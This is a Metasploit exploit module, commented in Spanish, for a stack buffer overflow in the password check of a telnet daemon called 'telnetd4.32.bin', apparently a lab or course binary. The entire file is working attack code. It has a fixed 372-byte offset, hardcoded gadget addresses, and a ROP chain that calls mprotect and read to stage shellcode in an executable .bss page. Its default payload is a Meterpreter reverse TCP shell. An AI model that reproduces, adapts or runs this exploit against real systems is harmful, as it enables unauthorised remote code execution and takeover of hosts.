class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking

  include Msf::Exploit::Remote::Tcp

  def initialize(info = {})
    super(update_info(info,
      'Name'           => 'Telnetd4.32.bin verifyUserPass Buffer Overflow',
      'Description'    => %q{
        Explota el desbordamiento de pila de verifyUserPass() en
        telnetd4.32.bin mediante una cadena ret2libc. mprotect() marca
        una pagina de .bss como RWX y read() recibe un payload de
        Metasploit antes de saltar a su entrada. Compatible con payloads
        de Linux/x86 que quepan en la pagina del stage.
      },
      'Author'         => ['SSI18'],
      'License'        => MSF_LICENSE,
      'References'     => [],
      'Platform'       => 'linux',
      'Arch'           => ARCH_X86,
      'Targets'        => [
        ['Linux x86 (telnetd4.32.bin, static ELF)', {
          'Offset'     => 372,
          'Mprotect'   => 0x08073150,
          'Read'       => 0x080726b0,
          'Retn12'     => 0x08072dfc, # add esp, 0xc; ret
          'BssPage'    => 0x0810f000,
          'PageLen'    => 0x1000,
        }]
      ],
      'Payload'        => {
        'Space'    => 4095,
        'BadChars' => "\x0a",
      },
      'DefaultTarget'  => 0,
      'DisclosureDate' => '2026-12-15',
      'DefaultOptions' => {
        'RPORT'  => 4218,
        'PAYLOAD' => 'linux/x86/meterpreter/reverse_tcp',
      }
    ))

    register_options([
      Opt::RPORT(4218),
      OptString.new('USERNAME', [true, 'Usuario enviado antes de la contraseña', 'pwn'])
    ])
  end

  def exploit
    connect

    payload_len = payload.encoded.length
    if payload_len > target['PageLen']
      fail_with(Failure::BadConfig,
                "Payload demasiado grande: #{payload_len} bytes (maximo #{target['PageLen']})")
    end

    # El protocolo pide primero el usuario y luego la contraseña.
    sock.put(datastore['USERNAME'] + "\n")
    sock.get_once(-1, 2)

    # ROP cdecl:
    # mprotect(BssPage, PageLen, PROT_READ|PROT_WRITE|PROT_EXEC)
    # read(0, BssPage, payload_len)
    # salto a BssPage
    rop = ''
    rop << [target['Mprotect']].pack('V')
    rop << [target['Retn12']].pack('V')
    rop << [target['BssPage']].pack('V')
    rop << [target['PageLen']].pack('V')
    rop << [7].pack('V')

    rop << [target['Read']].pack('V')
    rop << [target['Retn12']].pack('V')
    rop << [0].pack('V')
    rop << [target['BssPage']].pack('V')
    rop << [payload_len].pack('V')

    rop << [target['BssPage']].pack('V')

    stage1 = 'A' * target['Offset'] + rop

    print_status("Enviando credencial vulnerable (#{stage1.length} bytes)")
    sock.put(stage1 + "\n")

    # Da tiempo a gets() para retornar y a read_nocancel() para quedar bloqueada
    # esperando la segunda fase antes de enviar el payload por el socket.
    Rex::ThreadSafe.sleep(0.5)

    print_status("Enviando payload #{payload_len} bytes a 0x%08x" % target['BssPage'])
    sock.put(payload.encoded)

    handler
  ensure
    disconnect
  end
end